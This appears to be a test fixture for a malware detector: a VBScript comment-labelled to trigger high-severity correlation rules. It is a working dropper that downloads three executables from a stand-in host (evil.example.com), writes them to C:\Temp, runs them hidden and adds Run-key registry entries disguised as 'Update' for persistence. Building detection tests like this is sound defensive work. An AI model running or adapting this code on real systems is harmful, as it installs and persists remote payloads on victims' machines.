' Suspicious VBScript - WMI process creation and persistence
' Download -> Write -> Execute chain (should be HIGH/CRITICAL through correlation)

Dim shell, http, stream, payloadPath
Set shell = CreateObject("WScript.Shell")
Set http = CreateObject("WinHttp.WinHttpRequest.5.1")

' Stage 1: Download (3 downloads to meet min_count)
http.Open "GET", "http://evil.example.com/payload.exe", False
http.Send

Set http2 = CreateObject("WinHttp.WinHttpRequest.5.1")
http2.Open "GET", "http://evil.example.com/payload2.exe", False
http2.Send

Set http3 = CreateObject("WinHttp.WinHttpRequest.5.1")
http3.Open "GET", "http://evil.example.com/payload3.exe", False
http3.Send

' Stage 2: Write decoded payload to disk (3 streams to meet min_count)
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1 ' adTypeBinary
stream.Open
stream.Write http.ResponseBody
payloadPath = "C:\Temp\payload.exe"
stream.SaveToFile payloadPath, 2
stream.Close

Set stream2 = CreateObject("ADODB.Stream")
stream2.Type = 1
stream2.Open
stream2.Write http2.ResponseBody
payloadPath2 = "C:\Temp\payload2.exe"
stream2.SaveToFile payloadPath2, 2
stream2.Close

Set stream3 = CreateObject("ADODB.Stream")
stream3.Type = 1
stream3.Open
stream3.Write http3.ResponseBody
payloadPath3 = "C:\Temp\payload3.exe"
stream3.SaveToFile payloadPath3, 2
stream3.Close

' Stage 3: Run (3 executions to meet min_count)
shell.Run payloadPath, 0, False
shell.Run payloadPath2, 0, False
shell.Run payloadPath3, 0, False

' Persistence: Registry Run key (1 occurrence, min_count=1)
Dim reg
Set reg = CreateObject("WScript.Shell")
reg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update", payloadPath, "REG_SZ"
reg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update2", payloadPath2, "REG_SZ"
reg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update3", payloadPath3, "REG_SZ"
